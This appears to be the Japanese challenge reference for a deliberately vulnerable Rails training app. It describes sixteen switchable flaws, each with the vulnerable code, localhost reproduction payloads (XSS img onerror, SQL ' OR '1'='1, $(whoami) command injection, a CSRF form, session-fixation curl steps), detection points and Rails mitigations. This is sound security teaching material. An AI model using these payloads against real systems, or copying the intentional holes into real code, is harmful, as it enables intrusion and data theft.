# VulnDojo-Rails ドキュメント

セットアップ・起動方法・アーキテクチャはルートの [README.md](../README.md) を参照してください。
このディレクトリにはチャレンジのリファレンスと関連資料を置いています。

## ファイル一覧

- `README.md`: チャレンジリファレンス（このファイル）
- `rails_security_checklist.md`: Rails 7.1 セキュリティチェックリスト（安全な実装の根拠）

---

## チャレンジ一覧

| slug | タイトル | カテゴリ | 難易度 | CWE |
|------|---------|---------|-------|-----|
| `xss_raw` | Stored XSS via html_safe | xss | easy | CWE-79 |
| `sql_injection` | SQL Injection via search | injection | medium | CWE-89 |
| `csrf_skip` | CSRF protection disabled | csrf | easy | CWE-352 |
| `open_redirect` | Open Redirect via return_to | redirect | easy | CWE-601 |
| `idor` | Insecure Direct Object Reference (IDOR) | authorization | easy | CWE-639 |
| `session_fixation` | Session Fixation | session | medium | CWE-384 |
| `mass_assignment` | Mass Assignment via permit! | authorization | medium | CWE-915 |
| `regex_bypass` | Regex Bypass via ^ and $ | validation | medium | CWE-185 |
| `unsafe_file_upload` | Unsafe File Upload | upload | medium | CWE-434 |
| `log_leakage` | Log Leakage | logging | easy | CWE-532 |
| `css_injection` | CSS Injection via label color | xss | medium | CWE-79 |
| `header_removal` | HTTP Security Headers Removed | headers | easy | CWE-693 |
| `csp_disable` | Content Security Policy Disabled | headers | easy | CWE-693 |
| `command_injection` | Command Injection via filename sanitization | injection | hard | CWE-78 |
| `xss_stored_img` | Stored XSS via image caption | xss | easy | CWE-79 |
| `broken_auth_timing` | Timing Attack on Login (User Enumeration) | authentication | hard | CWE-208 |

---

## チャレンジ詳細

### xss_raw

```bash
VULN_CHALLENGES=xss_raw bin/rails server -b 127.0.0.1
```

タスクの `show` テンプレートが差し替えられ、タイトルが `@task.title.html_safe` で出力されます。
ERB の自動エスケープが無効になるため、タイトルに含まれた HTML タグがそのまま DOM に挿入されます。

再現手順:
1. タスクを新規作成し、タイトルに `<img src=x onerror="alert('XSS')">` を入力
2. タスク詳細ページを開くと img 要素が DOM に挿入される

> ベースアプリには CSP (`script-src: 'self'`) が設定されているため、インラインイベントハンドラ (`onerror` 等) の実行はブラウザによりブロックされます。JS を実際に実行させるには `csp_disable` と組み合わせてください。

```bash
VULN_CHALLENGES=xss_raw,csp_disable bin/rails server -b 127.0.0.1
```

検出ポイント: `lib/vulnerabilities/challenges/xss_raw.rb` の `@task.title.html_safe`

参考: https://guides.rubyonrails.org/security.html#cross-site-scripting-xss

---

### sql_injection

```bash
VULN_CHALLENGES=sql_injection bin/rails server -b 127.0.0.1
```

タスク一覧に検索フォームが追加され、`index` アクションが以下のクエリを実行します。

```ruby
Task.where("title LIKE '%#{params[:q]}%'")
```

文字列補間によりユーザー入力がそのまま SQL に展開されます。

再現手順:
1. タスク一覧の検索ボックスに `' OR '1'='1` を入力
2. 他ユーザのタスクを含む全件が返される

検出ポイント: `lib/vulnerabilities/challenges/sql_injection.rb` の `where("title LIKE '%#{params[:q]}%'")`

参考: https://guides.rubyonrails.org/security.html#sql-injection

---

### csrf_skip

通常時はセッション Cookie に `SameSite=Lax` を明示し、CSRF トークン検証を維持します。
`csrf_skip` を有効にすると、`TasksController.skip_forgery_protection` でタスク操作のトークン検証を無効化します。さらに HTTPS のリクエストに限り、ログイン時からセッション Cookie を `SameSite=None; Secure` に変更します。`HttpOnly` は維持します。

`SameSite=None` だけでは CSRF 脆弱性にはなりません。この教材ではトークン検証の無効化と組み合わせ、別 site から認証済みの POST を送れる条件を作っています。Cookie 発行直後のブラウザの例外には依存しません。

ブラウザでの再現手順:

1. 開発イメージを再ビルドします。Puma の TLS サポートに必要な `libssl-dev` を含みます。

   ```bash
   podman compose build web
   podman compose run --rm --service-ports -e VULN_CHALLENGES=csrf_skip web sh -c '
     bundle exec rails db:prepare &&
     bundle exec ruby -r ./test/integration/vulnerabilities/tls_helper -e "TLSHelper.prepare!" &&
     exec bundle exec puma -C /dev/null -b "ssl://0.0.0.0:3000?key=.e2e/tls/localhost.key&cert=.e2e/tls/localhost.crt"
   '
   ```

2. `https://localhost:3000` を開き、ローカル検証用の自己署名証明書を確認してログインします。通常の HTTP サーバーがポート 3000 を使用している場合は、先に停止してください。
3. 別のディレクトリに次の `attack.html` を保存し、そのディレクトリで `python3 -m http.server 3200 --bind 127.0.0.1` を起動します。

   ```html
   <form action="https://localhost:3000/tasks" method="post">
     <input name="task[title]" value="CSRF injected task">
     <button>Submit attack</button>
   </form>
   ```

4. 同じブラウザで `http://127.0.0.1:3200/attack.html` を開いて送信し、被害者のアカウントにタスクが作成されることを確認します。`localhost` と `127.0.0.1` を使い分け、単なる別ポートではなく別 site にします。
5. 対照試験では `VULN_CHALLENGES` を空にしてサーバーを再起動し、新しい browser context でログインします。同じ攻撃フォームからタスクが作成されないことを確認します。

HTTP でもログインは可能ですが、Cookie は `SameSite=Lax` のままです。ブラウザでの cross-site POST の再現には HTTPS を使用してください。次の curl は Cookie を手動付与してトークン検証の無効化を確認するだけで、ブラウザの SameSite 制御は検証しません。

```bash
curl -X POST http://localhost:3000/tasks \
  -d "task[title]=injected" \
  -b "_session_id=<セッションID>"
```

回帰テスト `tests/csrf-skip.e2e.ts` は独立した browser context とローカル HTTPS サーバーを使います。攻撃元ページはテストが起動する 127.0.0.1 の HTTP サーバーから配信し、localhost とは別 site にしています。通常フォームの成功、Cookie 属性、攻撃 POST の `Origin` / `Sec-Fetch-Site` / Cookie の実送信を検証し、無効時は 422 で拒否され、有効時はタスクが作成されることを確認します。自己署名証明書の受け入れはこのテストの context だけに限定し、SameSite や CSRF の保護はブラウザ側で無効化しません。

検出ポイント: `lib/vulnerabilities/challenges/csrf_skip.rb` の `TasksController.skip_forgery_protection` と `CrossSiteSession#allow_csrf_session_cookie`

参考:
- https://guides.rubyonrails.org/security.html#cross-site-request-forgery-csrf
- https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie

---

### open_redirect

```bash
VULN_CHALLENGES=open_redirect bin/rails server -b 127.0.0.1
```

`ApplicationController#safe_redirect_to` が上書きされ、`return_to` パラメータの値を検証せずに `redirect_to` に渡します（`allow_other_host: true`）。
フィッシング攻撃などでユーザーを外部サイトへ誘導できます。

再現手順:
1. ブラウザで以下の URL を開く（ログイン後にリダイレクトされる）

```
http://localhost:3000/session/new?return_to=https://example.com
```

検出ポイント: `lib/vulnerabilities/challenges/open_redirect.rb` の `redirect_to url, allow_other_host: true`

参考: https://guides.rubyonrails.org/security.html#redirection

---

### idor

```bash
VULN_CHALLENGES=idor bin/rails server -b 127.0.0.1
```

`TasksController#set_task` が `current_user.tasks.find` から `Task.find` に差し替えられます。
所有者のスコープがなくなるため、任意のタスク ID を URL に指定すると他ユーザのタスクにアクセスできます。

再現手順:
1. ユーザー A でタスクを作成し、そのタスク ID を控える
2. 別のユーザー B でログインし、`/tasks/:id` に直接アクセス

検出ポイント: `lib/vulnerabilities/challenges/idor.rb` の `Task.find(params[:id])`（所有者スコープなし）

参考: https://guides.rubyonrails.org/security.html#unauthorized-viewing

---

### session_fixation

```bash
VULN_CHALLENGES=session_fixation bin/rails server -b 127.0.0.1
```

`SessionsController#create` が上書きされ、`reset_session` が呼ばれなくなります。
アプリは ActiveRecordStore を使用しており、セッション ID はサーバー側 DB で管理されます。
攻撃者が事前に取得したセッション ID を被害者に使わせると、ログイン後も攻撃者の ID で被害者のセッションにアクセスできます。

再現手順:
1. 攻撃者: `GET /login` でセッション Cookie (`_session_id=XXXXX`) を取得
2. 被害者: 同じ `_session_id=XXXXX` を Cookie にセットした状態でログイン
   （XSS や中間者攻撃でセッション ID を固定化するシナリオ）
3. 攻撃者: `_session_id=XXXXX` のまま `/tasks` にアクセス → 200（乗っ取り成功）

```bash
# curl での確認例
SESSION=$(curl -si http://localhost:3000/login | grep set-cookie | grep -o '_session_id=[^;]*')
# 被害者ログイン（同じセッションIDを使用）
curl -b "$SESSION" -c /tmp/victim.txt -X POST http://localhost:3000/login \
  -d "email=victim@example.com&password=password123&authenticity_token=..."
# 攻撃者: 同じセッションIDで認証済みページにアクセス
curl -b "$SESSION" http://localhost:3000/tasks
```

検出ポイント: `lib/vulnerabilities/challenges/session_fixation.rb` から `reset_session` が抜けている

参考: https://guides.rubyonrails.org/security.html#session-fixation

---

### mass_assignment

```bash
VULN_CHALLENGES=mass_assignment bin/rails server -b 127.0.0.1
```

`task_params` が `params.require(:task).permit!` に差し替えられます。
全パラメータが許可されるため、`user_id` や `updated_at` などの保護属性も変更できます。

タスクの show / index ページには `updated_at`（更新日時）が表示されるため、タイムスタンプの上書きが成功したかどうかを画面で確認できます。

user_id を上書きする手順:
1. タスク更新リクエストに `task[user_id]=2` を追加して送信
2. タスクの所有者が別ユーザーに変更される

updated_at を上書きする手順:
1. タスク更新リクエストに `task[updated_at]=2000-01-01 00:00:00` を追加して送信

```bash
curl -X PATCH http://localhost:3000/tasks/1 \
  -d "task[title]=test&task[updated_at]=2000-01-01+00:00:00" \
  -H "Cookie: <session_cookie>"
```

2. タスク詳細ページの「更新日時」が `2000-01-01 00:00:00` になっていれば成功

検出ポイント: `lib/vulnerabilities/challenges/mass_assignment.rb` の `params.require(:task).permit!`

参考: https://guides.rubyonrails.org/security.html#mass-assignment

---

### regex_bypass

```bash
VULN_CHALLENGES=regex_bypass bin/rails server -b 127.0.0.1
```

`User` モデルの名前の形式チェックが `\A...\z` から `^...$` に差し替えられ、ヘッダーの名前がエスケープされずに出力されます。
`^` と `$` は行ごとにマッチするため、どれか1行が形式に合えば、ほかの行に何を書いてもバリデーションを通ります。

再現手順:
1. サインアップ画面を開き、CSRF トークンとセッション Cookie を取得する
2. 名前を次の2行にして登録する。名前の入力欄は改行を取り除き、フォームから送ると改行が `\r\n` に変わるため、curl などで改行を `%0A` として送る

```
alice
<img src=x onerror=alert(1)>
```

3. `^[\p{Word}-]+$` は1行目にマッチするため登録でき、全ページのヘッダーに `<img src=x onerror=alert(1)>` がそのまま入る
4. CSP がインラインのイベントハンドラを止めるため、アラートを出すには csp_disable も有効にする

```bash
# curl での確認例
JAR=$(mktemp)
TOKEN=$(curl -s -c $JAR -b $JAR http://localhost:3000/signup \
  | grep -o 'name="authenticity_token" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"$//')
# 名前は改行を %0A のまま送るため --data-binary を使う
curl -s -c $JAR -b $JAR -o /dev/null -w '%{http_code}\n' http://localhost:3000/signup \
  --data-urlencode "authenticity_token=$TOKEN" \
  --data-binary "user%5Bname%5D=alice%0A%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E" \
  --data-urlencode "user[email]=alice@example.com" \
  --data-urlencode "user[password]=password123" \
  --data-urlencode "user[password_confirmation]=password123"
# 302 なら登録成功。ヘッダーにタグがそのまま入っている
curl -s -b $JAR http://localhost:3000/tasks | grep -A1 '👤'
```

検出ポイント: `lib/vulnerabilities/challenges/regex_bypass.rb` の `/^[\p{Word}-]+$/` と `multiline: true`、ヘッダーの `<%== user.name %>`

参考: https://guides.rubyonrails.org/security.html#regular-expressions

---

### unsafe_file_upload

```bash
VULN_CHALLENGES=unsafe_file_upload bin/rails server -b 127.0.0.1
```

`Task#acceptable_attachment` バリデーションメソッドが空のメソッドで上書きされます。
MIME タイプのホワイトリスト検証が無効化され、任意のファイルをアップロードできます。

再現手順:
1. タスクの添付ファイルとして `.sh` や `.exe` ファイルをアップロード
2. エラーなくアップロードが完了する

検出ポイント: `lib/vulnerabilities/challenges/unsafe_file_upload.rb` の `define_method(:acceptable_attachment) { }`

参考: https://guides.rubyonrails.org/security.html#file-uploads

---

### log_leakage

```bash
VULN_CHALLENGES=log_leakage bin/rails server -b 127.0.0.1
```

`Rails.application.config.filter_parameters` がクリアされます。
通常はフィルタされる `password`、`secret_note` などがログに平文で記録されます。

再現手順:
1. ログインまたはタスク作成を実行
2. `log/development.log` を確認するとパスワードが平文で記録されている

検出ポイント: `lib/vulnerabilities/challenges/log_leakage.rb` の `filter_parameters.clear`

参考: https://guides.rubyonrails.org/security.html#logging

---

### css_injection

```bash
VULN_CHALLENGES=css_injection bin/rails server -b 127.0.0.1
```

タスクの `show` テンプレートが差し替えられ、ラベルカラー (`@task.color`) がバリデーションなしで `style` 属性に直接埋め込まれます。
CSS を使ったページ改ざんや、ブラウザによってはデータ窃取が可能になります。

再現手順:
1. タスク作成・編集フォームの「ラベルカラー」欄に以下を入力して保存

```
red;position:fixed;top:0;left:0;width:100%;height:100%;z-index:9999
```

2. タスク詳細ページを開くとページ全体が赤く塗りつぶされる

検出ポイント: `lib/vulnerabilities/challenges/css_injection.rb` の `style="border-left: 4px solid <%= @task.color %>"`

参考: https://guides.rubyonrails.org/security.html#css-injection

---

### header_removal

```bash
VULN_CHALLENGES=header_removal bin/rails server -b 127.0.0.1
```

`Rails.application.config.action_dispatch.default_headers` が空ハッシュに設定されます。
`X-Frame-Options`、`X-Content-Type-Options`、`X-XSS-Protection` などのセキュリティヘッダが削除されます。

再現手順:
1. レスポンスヘッダを確認する

```bash
curl -I http://localhost:3000/tasks
```

2. `X-Frame-Options` 等のヘッダが存在しないことを確認

検出ポイント: `lib/vulnerabilities/challenges/header_removal.rb` の `default_headers = {}`

参考: https://guides.rubyonrails.org/security.html#default-headers

---

### csp_disable

```bash
VULN_CHALLENGES=csp_disable bin/rails server -b 127.0.0.1
```

`ApplicationController.content_security_policy(false)` が呼ばれ、CSP ヘッダが削除されます。
インラインスクリプトの実行制限がなくなり、XSS の影響が大きくなります。

再現手順:
1. レスポンスヘッダを確認する

```bash
curl -I http://localhost:3000/tasks
```

2. `Content-Security-Policy` ヘッダが存在しないことを確認

検出ポイント: `lib/vulnerabilities/challenges/csp_disable.rb` の `content_security_policy(false)`

参考: https://guides.rubyonrails.org/security.html#content-security-policy

---

### command_injection

```bash
VULN_CHALLENGES=command_injection bin/rails server -b 127.0.0.1
```

`TasksController#export` が上書きされ、CSV ファイル名の特殊文字除去にシェルコマンドが使われます。

```ruby
safe_name = `echo #{name} | tr -cd '[:alnum:]_-'`.strip
```

開発者が `tr` で英数字以外を取り除こうとしていますが、`$(whoami)` 等のコマンド置換は `tr` が処理する前にシェルが展開するため、任意のコマンドを実行できます。

再現手順:
1. CSV エクスポートを以下の URL でリクエスト

```
GET /tasks/export?name=$(whoami)
```

2. レスポンスヘッダの `Content-Disposition` にコマンド実行結果が含まれる

検出ポイント: `lib/vulnerabilities/challenges/command_injection.rb` の `` `echo #{name} | tr -cd '[:alnum:]_-'` ``

参考: https://guides.rubyonrails.org/security.html#command-line-injection

---

### xss_stored_img

```bash
VULN_CHALLENGES=xss_stored_img bin/rails server -b 127.0.0.1
```

タスクの description が `html_safe` で出力され、imgタグ等のHTMLがそのまま挿入されます。

再現手順:
1. description に `<img src=x onerror="window.__xss=1">` などを入力してタスクを作成
2. タスク詳細ページを開く

> CSP有効時（デフォルト）: onerror等のインラインJSは発火しません（window.__xssはセットされない）。
> csp_disable有効時: onerrorが実行され、window.__xss=1 となります。

検出ポイント: `lib/vulnerabilities/challenges/xss_stored_img.rb` の `@task.description.html_safe`

#### ブラウザテスト
`tests/xss-stored-img.e2e.ts` では e2e で Chromium を操作し、img タグの DOM への挿入と、onerror による JavaScript の実行を `window.__xss` で検証しています。
このため、CSP有効/無効の両方でテストし、JS実行の有無を自動で確認できます。

参考: https://guides.rubyonrails.org/security.html#cross-site-scripting-xss

---

### broken_auth_timing

```bash
VULN_CHALLENGES=broken_auth_timing bin/rails server -b 127.0.0.1
```

`SessionsController#create` が差し替えられ、ユーザーが見つからない場合に bcrypt 比較をスキップして即 return します。
存在するメールアドレスへのログイン試行は bcrypt のハッシュ計算（高コスト）を経由するため応答が遅く、
存在しないアドレスは即座に返ります。このタイミング差からユーザー列挙が可能になります（CWE-208）。

再現手順:
1. 存在するメールアドレスと存在しないメールアドレスに対してログインを複数回試行し、応答時間を計測

```bash
# 存在するユーザー（bcrypt 比較あり → 遅い）
time curl -s -X POST http://localhost:3000/login \
  -d "email=alice@example.com&password=wrong&authenticity_token=TOKEN" \
  -b "_session_id=COOKIE" -o /dev/null

# 存在しないユーザー（bcrypt スキップ → 速い）
time curl -s -X POST http://localhost:3000/login \
  -d "email=nobody@example.com&password=wrong&authenticity_token=TOKEN" \
  -b "_session_id=COOKIE" -o /dev/null
```

2. 存在しないユーザーへのレスポンスが明らかに速ければ、タイミング差によるユーザー列挙が成功

> 安全な実装では `User.authenticate_by(email:, password:)` を使用します。ユーザーが存在しない場合もダミー bcrypt を実行して定数時間を保証します（`app/controllers/sessions_controller.rb`）。

検出ポイント: `lib/vulnerabilities/challenges/broken_auth_timing.rb` の `find_by` → `unless user; return; end`（bcrypt スキップ）

参考: 
  - https://api.rubyonrails.org/v8.1/classes/ActiveRecord/SecurePassword/ClassMethods.html
  - https://owasp.org/www-community/attacks/Timing_attack

---

## セキュアコーディングリファレンス

### Rails セキュリティガイド

- https://guides.rubyonrails.org/security.html

### Rails 組み込みのセキュリティ機能

| 機能 / メソッド | 用途 | リファレンス |
|----------------|------|------------|
| `User.authenticate_by(...)` | タイミング攻撃対策付き認証（ユーザー不在時もダミー bcrypt を実行） | [API](https://api.rubyonrails.org/classes/ActiveRecord/SecurePassword/ClassMethods.html#method-i-authenticate_by) |
| `reset_session` | ログイン時のセッション固定（Session Fixation）対策 | [API](https://api.rubyonrails.org/classes/ActionDispatch/Request.html#method-i-reset_session) |
| `params.expect(...)` / `params.permit(...)` | Strong Parameters によるマスアサインメント対策 | [ガイド](https://guides.rubyonrails.org/action_controller_overview.html#strong-parameters) |
| `protect_from_forgery` | CSRF トークン検証（デフォルト有効） | [API](https://api.rubyonrails.org/classes/ActionController/RequestForgeryProtection/ClassMethods.html) |
| `html_escape` / `h()` | 手動 HTML エスケープ（XSS 対策） | [セキュリティガイド](https://guides.rubyonrails.org/security.html#cross-site-scripting-xss) |
| `sanitize(...)` | 許可タグ以外を除去する HTML サニタイズ | [API](https://api.rubyonrails.org/classes/ActionView/Helpers/SanitizeHelper.html) |
| `content_security_policy` | CSP ヘッダの設定（インラインスクリプト制限など） | [セキュリティガイド](https://guides.rubyonrails.org/security.html#content-security-policy-header) |
| `config.filter_parameters` | ログへの機密パラメータ出力を抑制 | [ガイド](https://guides.rubyonrails.org/configuring.html#config-filter-parameters) |
| `config.action_dispatch.default_headers` | デフォルトセキュリティヘッダ（X-Frame-Options 等）の設定 | [ガイド](https://guides.rubyonrails.org/configuring.html#config-action-dispatch-default-headers) |
| `SecureRandom.urlsafe_base64` | 推測困難なランダムトークン生成 | [Ruby docs](https://docs.ruby-lang.org/en/master/Random/Formatter.html#method-i-urlsafe_base64) |
